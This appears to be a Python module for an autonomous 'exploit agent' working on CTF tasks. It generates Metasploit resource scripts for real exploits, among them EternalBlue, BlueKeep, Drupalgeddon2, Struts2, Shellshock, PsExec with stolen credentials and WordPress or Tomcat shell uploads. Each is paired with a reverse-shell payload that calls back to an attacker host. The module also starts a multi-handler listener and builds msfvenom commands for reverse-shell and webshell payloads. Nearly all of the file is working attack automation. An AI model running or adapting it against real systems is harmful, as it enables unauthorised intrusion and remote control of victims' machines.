"""
msf_builder.py — generates Metasploit resource scripts (.rc) for common
CTF exploit modules. The exploit agent calls these instead of
constructing raw msfconsole commands itself.
"""

import os
from dataclasses import dataclass
from typing import Optional


@dataclass
class MSFModule:
    module: str
    options: dict
    payload: str = "generic/shell_reverse_tcp"
    description: str = ""


# ─── Common CTF exploit templates ────────────────────────────────────────────

def eternalblue(target: str, lhost: str, lport: int) -> str:
    return _build_rc(MSFModule(
        module="exploit/windows/smb/ms17_010_eternalblue",
        options={"RHOSTS": target},
        payload="windows/x64/shell_reverse_tcp",
        description="EternalBlue MS17-010 (WannaCry/NotPetya vector)",
    ), lhost, lport)


def bluekeep(target: str, lhost: str, lport: int) -> str:
    return _build_rc(MSFModule(
        module="exploit/windows/rdp/cve_2019_0708_bluekeep_rce",
        options={"RHOSTS": target, "TARGET": "2"},
        payload="windows/x64/shell_reverse_tcp",
        description="BlueKeep RDP RCE (CVE-2019-0708)",
    ), lhost, lport)


def psexec(target: str, lhost: str, lport: int, user: str, password: str) -> str:
    return _build_rc(MSFModule(
        module="exploit/windows/smb/psexec",
        options={"RHOSTS": target, "SMBUser": user, "SMBPass": password},
        payload="windows/x64/shell_reverse_tcp",
        description="PsExec with stolen credentials",
    ), lhost, lport)


def shellshock(target: str, lhost: str, lport: int, uri: str = "/cgi-bin/status") -> str:
    return _build_rc(MSFModule(
        module="exploit/multi/http/apache_mod_cgi_bash_env_exec",
        options={"RHOSTS": target, "TARGETURI": uri},
        payload="linux/x86/shell_reverse_tcp",
        description="Shellshock (CVE-2014-6271)",
    ), lhost, lport)


def drupalgeddon2(target: str, lhost: str, lport: int) -> str:
    return _build_rc(MSFModule(
        module="exploit/unix/webapp/drupal_drupalgeddon2",
        options={"RHOSTS": target},
        payload="php/meterpreter/reverse_tcp",
        description="Drupalgeddon2 (CVE-2018-7600)",
    ), lhost, lport)


def struts_rce(target: str, lhost: str, lport: int, uri: str = "/showcase.action") -> str:
    return _build_rc(MSFModule(
        module="exploit/multi/http/struts2_content_type_ognl",
        options={"RHOSTS": target, "TARGETURI": uri},
        payload="linux/x64/shell_reverse_tcp",
        description="Apache Struts2 RCE (CVE-2017-5638)",
    ), lhost, lport)


def tomcat_mgr(target: str, lhost: str, lport: int, user: str = "tomcat", password: str = "tomcat", port: int = 8080) -> str:
    return _build_rc(MSFModule(
        module="exploit/multi/http/tomcat_mgr_upload",
        options={"RHOSTS": target, "RPORT": str(port), "HttpUsername": user, "HttpPassword": password},
        payload="java/shell_reverse_tcp",
        description="Tomcat Manager WAR upload",
    ), lhost, lport)


def samba_usermap(target: str, lhost: str, lport: int) -> str:
    return _build_rc(MSFModule(
        module="exploit/multi/samba/usermap_script",
        options={"RHOSTS": target},
        payload="cmd/unix/reverse_netcat",
        description="Samba usermap_script (CVE-2007-2447)",
    ), lhost, lport)


def wordpress_admin_shell(target: str, lhost: str, lport: int, user: str = "admin", password: str = "admin") -> str:
    return _build_rc(MSFModule(
        module="exploit/unix/webapp/wp_admin_shell_upload",
        options={"RHOSTS": target, "USERNAME": user, "PASSWORD": password},
        payload="php/meterpreter/reverse_tcp",
        description="WordPress Admin shell upload",
    ), lhost, lport)


def multi_handler(lhost: str, lport: int, payload: str = "linux/x64/shell_reverse_tcp") -> str:
    """Generic reverse shell catcher."""
    lines = [
        f"use exploit/multi/handler",
        f"set PAYLOAD {payload}",
        f"set LHOST {lhost}",
        f"set LPORT {lport}",
        "set ExitOnSession false",
        "exploit -j",
    ]
    path = f"/tmp/msf_handler_{lport}.rc"
    with open(path, "w") as f:
        f.write("\n".join(lines))
    return path


# ─── Builder ─────────────────────────────────────────────────────────────────

def _build_rc(mod: MSFModule, lhost: str, lport: int) -> str:
    """Build an .rc file and return its path."""
    lines = [
        f"# {mod.description}",
        f"use {mod.module}",
    ]
    for k, v in mod.options.items():
        lines.append(f"set {k} {v}")
    lines += [
        f"set PAYLOAD {mod.payload}",
        f"set LHOST {lhost}",
        f"set LPORT {lport}",
        "set VERBOSE true",
        "run",
        "exit",
    ]
    rc_path = f"/tmp/msf_{mod.module.replace('/', '_')}.rc"
    with open(rc_path, "w") as f:
        f.write("\n".join(lines))
    return rc_path


# ─── Payload presets ─────────────────────────────────────────────────────────

PAYLOADS = {
    "linux_elf":       ("linux/x64/shell_reverse_tcp",    "elf"),
    "linux_py":        ("linux/x64/shell_reverse_tcp",    "py"),
    "windows_exe":     ("windows/x64/shell_reverse_tcp",  "exe"),
    "windows_ps1":     ("windows/x64/powershell_reverse_tcp", "ps1"),
    "php_webshell":    ("php/reverse_php",                "raw"),
    "java_war":        ("java/shell_reverse_tcp",         "war"),
    "aspx":            ("windows/shell_reverse_tcp",      "aspx"),
}


def payload_cmd(lhost: str, lport: int, preset: str = "linux_elf", output: str = "/tmp/payload") -> str:
    """Return the msfvenom command string for a given preset."""
    if preset not in PAYLOADS:
        preset = "linux_elf"
    p, fmt = PAYLOADS[preset]
    out = f"{output}.{fmt}"
    return f"msfvenom -p {p} LHOST={lhost} LPORT={lport} -f {fmt} -o {out}"
